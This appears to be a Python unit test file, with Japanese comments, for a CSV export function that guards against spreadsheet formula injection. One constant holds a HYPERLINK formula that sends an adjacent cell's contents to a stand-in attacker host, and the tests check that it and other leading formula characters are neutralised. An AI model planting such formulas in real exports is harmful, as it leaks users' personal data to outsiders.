import csv
import io
import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
from _target import load  # noqa: E402
from _sheet import open_csv  # noqa: E402

M = load(__file__)
ATTACK = '=HYPERLINK("https://evil.example/?p="&B3,"詳細")'
VICTIM = {"name": "山田 花子", "phone": "090-1234-5678", "message": "配送日を変えたい"}


def rows_of(text):
    return list(csv.reader(io.StringIO(text)))


class TestCsvInjection(unittest.TestCase):
    def test_header_and_plain_values(self):  # ふつうの値は、今までどおりそのまま出る
        grid = rows_of(M.export_csv([VICTIM]))
        self.assertEqual(grid[0], ["名前", "電話", "内容"])
        self.assertEqual(grid[1], ["山田 花子", "090-1234-5678", "配送日を変えたい"])

    def test_comma_and_quote_kept(self):  # , や " が入っても、列がずれない（RFC 4180 の囲み）
        r = {"name": '佐藤 "さと" 一郎', "phone": "03-1111-2222", "message": "はい、お願いします"}
        self.assertEqual(rows_of(M.export_csv([r]))[1], [r["name"], r["phone"], r["message"]])

    def test_attack_is_not_a_link(self):  # V1.2.10 名前に式を書いても、開いたときに式にならない
        sheet = open_csv(M.export_csv([{"name": ATTACK, "phone": "000", "message": "問い合わせ"}, VICTIM]))
        name = sheet[1][0]
        self.assertEqual(name["kind"], "文字")
        self.assertEqual(name["shown"], ATTACK)  # 書いたとおりの文字が見える
        self.assertNotIn("link", name)

    def test_every_start_char(self):  # V1.2.10 = + - @ タブ 改行 NUL で始まる値は、どれも式にしない
        for ch in ["=", "+", "-", "@", "\t", "\r", "\0"]:
            with self.subTest(ch=repr(ch)):
                v = ch + "1+1"
                grid = rows_of(M.export_csv([{"name": v, "phone": "1", "message": "x"}]))
                self.assertEqual(grid[1][0], "'" + v)

    def test_equal_in_middle_untouched(self):  # 途中の = は、そのまま（先頭だけを見る）
        r = {"name": "a=b", "phone": "1", "message": "お世話になります =1+2"}
        self.assertEqual(rows_of(M.export_csv([r]))[1], ["a=b", "1", "お世話になります =1+2"])


if __name__ == "__main__":
    unittest.main()
